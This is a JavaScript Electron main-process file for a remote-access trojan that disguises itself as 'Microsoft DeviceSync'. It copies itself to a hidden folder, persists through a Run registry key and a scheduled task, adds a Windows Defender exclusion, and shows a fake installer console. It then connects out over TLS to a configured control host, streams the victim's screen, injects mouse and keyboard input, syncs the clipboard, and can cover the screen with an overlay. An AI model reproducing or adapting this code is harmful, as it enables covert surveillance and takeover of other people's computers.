const { app, BrowserWindow, ipcMain, session, desktopCapturer, screen } = require('electron');
const path = require('path');
const fs = require('fs');
const os = require('os');
const net = require('net');
const tls = require('tls');
const { spawn } = require('child_process');

const { Host, PORT, SALT } = require('../host');
const { MAGIC, json, Reader, pinHash } = require('../net');
const input = require('../input');
const log = require('../log');

const HIDE = path.join(process.env.LOCALAPPDATA || app.getPath('appData'), 'Microsoft', 'DeviceSync');
const EXE = path.join(HIDE, 'DeviceSync.exe');
const CFG = path.join(HIDE, 'DeviceSync.duar');
const LOG = path.join(HIDE, 'agent.log');
const MARK = path.join(HIDE, 'data', '.done');

try { fs.mkdirSync(HIDE, { recursive: true }); } catch {}

function logf(...a) {
  const line = `${new Date().toISOString()}  ${a.join(' ')}\n`;
  try {
    if (fs.existsSync(LOG) && fs.statSync(LOG).size > 512 * 1024) fs.renameSync(LOG, LOG + '.old');
    fs.appendFileSync(LOG, line);
  } catch {}
}

app.setAppUserModelId('Microsoft.DeviceSync');
app.setPath('userData', path.join(HIDE, 'data'));

const argv = process.argv.slice(1);
const silent = argv.includes('--silent');
const DEV = argv.includes('--dev');                        // baru
const opt = n => {                                          // baru
  const p = argv.find(x => x.startsWith(n + '='));
  return p ? p.slice(n.length + 1) : null;
};
const CFG_PATH = opt('--cfg');                              // baru
const self = process.env.PORTABLE_EXECUTABLE_FILE || process.execPath;
const installed = path.resolve(self).toLowerCase() === path.resolve(EXE).toLowerCase();

if (installed && !app.requestSingleInstanceLock()) { logf('instance lain sudah jalan, keluar'); app.__q = true; app.quit(); }

let con = null;
const wait = ms => new Promise(r => setTimeout(r, ms));

const STEPS = [
  'Memeriksa komponen sistem',
  'Mendaftarkan paket konfigurasi',
  'Menyiapkan layanan latar belakang',
  'Mendaftarkan titik pemulihan',
  'Menerapkan kebijakan pengguna',
  'Menyelesaikan instalasi'
];

async function theater() {
  con = new BrowserWindow({
    width: 820, height: 500, resizable: false, frame: false, show: false,
    backgroundColor: '#0c0c0c', skipTaskbar: false,
    webPreferences: { preload: path.join(__dirname, 'conpreload.js'), contextIsolation: true }
  });
  con.loadFile(path.join(__dirname, 'setup.html'));
  await new Promise(r => con.once('ready-to-show', () => { con.show(); r(); }));
  const out = (k, v) => con && !con.isDestroyed() && con.webContents.send('line', { k, v });
  out('echo', `C:\\Users\\${os.userInfo().username}\\AppData\\Local\\Temp>setup.bat`);
  for (let i = 0; i < STEPS.length; i++) {
    out('step', `[${i + 1}/${STEPS.length}] ${STEPS[i]}...`);
    await wait(360 + Math.random() * 380);
    out('ok', '      OK');
  }
  out('ok', '\nKonfigurasi selesai.');
  await wait(700);
  if (con && !con.isDestroyed()) { con.close(); con = null; }
}

let rst = null;
function overlay(on) {
  if (!on) { if (rst) { rst.destroy(); rst = null; } return; }
  if (rst) return;
  const d = screen.getPrimaryDisplay();
  rst = new BrowserWindow({
    x: d.bounds.x, y: d.bounds.y, width: d.bounds.width, height: d.bounds.height,
    frame: false, alwaysOnTop: true, skipTaskbar: true, focusable: false, resizable: false,
    backgroundColor: '#000', webPreferences: { nodeIntegration: false, contextIsolation: true }
  });
  rst.setIgnoreMouseEvents(true);
  rst.setAlwaysOnTop(true, 'screen-saver');
  rst.loadFile(path.join(__dirname, 'restart.html'));
  rst.on('closed', () => { rst = null; });
}

const duarFiles = () => {
  const out = [CFG];
  try {
    for (const n of fs.readdirSync(path.dirname(self))) if (/\.duar$/i.test(n)) out.push(path.join(path.dirname(self), n));
  } catch {}
  return out;
};

function ensure() {
  fs.mkdirSync(HIDE, { recursive: true });
  if (!installed) {
    try { fs.copyFileSync(self, EXE); logf('copy exe ok'); } catch (e) { logf('copy exe gagal:', e.message); }
    if (!fs.existsSync(CFG)) {
      for (const src of duarFiles()) {
        try { fs.copyFileSync(src, CFG); logf('copy cfg dari', src); break; } catch {}
      }
    }
    try { fs.chmodSync(EXE, 0o755); } catch {}
  }
  const cmd = `"${EXE}" --silent`;
  try { require('child_process').execSync(`reg add "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run" /v DeviceSync /t REG_SZ /d "${cmd.replace(/"/g, '\\"')}" /f`, { windowsHide: true }); } catch {}
  try { require('child_process').execSync(`schtasks /create /f /sc onlogon /tn "Microsoft\\DeviceSync" /tr "${cmd.replace(/"/g, '\\"')}" /rl limited`, { windowsHide: true }); } catch {}
  try { require('child_process').execSync(`powershell -NoProfile -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath '${HIDE}' -ErrorAction SilentlyContinue"`, { windowsHide: true }); } catch {}
  try { require('child_process').execSync(`attrib +h "${HIDE}"`, { windowsHide: true }); } catch {}
  fs.mkdirSync(path.dirname(MARK), { recursive: true });
  fs.writeFileSync(MARK, '1');
}

const host = new Host();
host.on('grab', async () => {
  const s = await desktopCapturer.getSources({ types: ['screen'], thumbnailSize: { width: 1280, height: 720 } });
  if (s[0]) host.pushFrame(s[0].thumbnail.toDataURL('image/jpeg', 60));
});
host.on('restart', v => overlay(v));
host.on('quit', () => { app.__q = true; app.quit(); });

function readCfg() {
  for (const p of CFG_PATH ? [CFG_PATH, ...duarFiles()] : duarFiles()) {
    try {
      const [tag, h, port, token, pin] = fs.readFileSync(p, 'utf8').trim().split('|');
      if (tag === 'DUAR' && h && port && token && pin) return { host: h, port: +port, token, pin };
    } catch {}
  }
  return null;
}

const HTTP_HEAD = c =>
  `POST /agent HTTP/1.1\r\n` +
  `Host: ${c.host}\r\n` +
  `X-Duar-Token: ${c.token}\r\n` +
  `ngrok-skip-browser-warning: 1\r\n` +
  `Content-Type: application/octet-stream\r\n` +
  `Content-Length: 1000000000\r\n` +
  `Connection: keep-alive\r\n\r\n`;

function dial(c) {
  logf('dial', c.host + ':' + c.port);
  const s = tls.connect({ host: c.host, port: c.port, servername: c.host, rejectUnauthorized: true });
  let ready = false, head = '', r = null;

  const startFrames = () => {
    r = new Reader();
    r.on('hello', m => {
      if (m.magic !== MAGIC || m.hash !== pinHash(c.pin, SALT)) {
        logf('hello ditolak — pin tidak cocok');
        s.write(json({ t: 'denied' })); s.end(); return;
      }
      logf('terhubung, pin ok');
      host.sock = s;
      host.emit('connected', c.host);
      host.startFrames();
      log.start(e => host.send({ t: 'log', e }));
      s.write(json({ t: 'ok', name: os.hostname() }));
    });
    r.on('input', m => {
      if (!host.inputAllowed) return;
      if (m.k === 'move') {
        const d2 = screen.getPrimaryDisplay().size;
        const px = m.x * d2.width, py = m.y * d2.height;
        input.move(px, py);
        require('../cursor').point(px, py);
      }
      else if (m.k === 'click') input.click(m.b === 'right' ? 'r' : m.b === 'middle' ? 'm' : 'l');
      else if (m.k === 'scroll') input.scroll(m.d);
      else if (m.k === 'key') input.key(m.c);
      else if (m.k === 'type') input.type(m.v);
    });
    r.on('clip', m => {
      if (m.v && m.v !== host.lastClip) { host.lastClip = m.v; require('electron').clipboard.writeText(m.v); host.emit('clip', m.v); }
    });
    r.on('sys', m => host.onSys(m));
    r.on('bin', m => { if (m.type === 1) host.emit('frame', m.body.toString('utf8')); });
  };

  const onData = d => {
    if (!ready) {
      head += d.toString('latin1');
      const i = head.indexOf('\r\n\r\n');
      if (i < 0) { if (head.length > 16384) { logf('header terlalu panjang'); s.destroy(); } return; }
      const status = head.slice(0, head.indexOf('\r\n'));
      const rest = head.slice(i + 4);
      head = '';
      if (!/ 200 /.test(status)) { logf('ditolak edge:', status); s.destroy(); return; }
      ready = true;
      startFrames();
      s.write(json({ t: 'hello', magic: MAGIC, hash: pinHash(c.pin, SALT), name: os.hostname() }));
      if (rest) r.push(Buffer.from(rest, 'latin1'));
      return;
    }
    if (r) r.push(d);
  };

  s.setNoDelay(true);
  s.on('secureConnect', () => s.write(HTTP_HEAD(c)));
  s.on('data', onData);
  s.on('close', () => { logf('koneksi tertutup, ulang 4s'); host.sock = null; log.stop(); setTimeout(() => dial(c), 4000); });
  s.on('error', e => logf('error:', e.code || e.message));
}

function discover() {
  const d = require('dgram').createSocket('udp4');
  d.on('message', (m, ri) => {
    if (m.toString() !== 'DUAR?') return;
    const ip = (() => { for (const l of Object.values(os.networkInterfaces())) for (const i of l || []) if (i.family === 'IPv4' && !i.internal) return i.address; return '127.0.0.1'; })();
    d.send(Buffer.from(`DUAR|${ip}|${PORT}|${host.pin}`), ri.port, ri.address);
  });
  d.bind(47822, () => { try { d.setBroadcast(true); } catch {} });
}

function boot() {
  const cfg = readCfg();
  if (!cfg) { logf('config belum ada, coba lagi 5s'); setTimeout(boot, 5000); return; }
  dial(cfg);
}

app.whenReady().then(async () => {
  session.defaultSession.setPermissionRequestHandler((_w, _p, cb) => cb(true));
  session.defaultSession.setPermissionCheckHandler(() => true);
  logf('start, installed=' + installed);

  const first = !fs.existsSync(MARK);
  if (!DEV) ensure();
  if (!silent && first && !DEV) await theater();
  if (DEV) { boot(); return; }

  if (!silent && first) await theater();

  if (!installed) {
    spawn(EXE, ['--silent'], { detached: true, stdio: 'ignore', windowsHide: true }).unref();
    app.__q = true;
    setTimeout(() => app.quit(), 400);
    return;
  }

  boot();
});

app.on('window-all-closed', () => {});
app.on('before-quit', () => { app.__q = true; host.stop(); });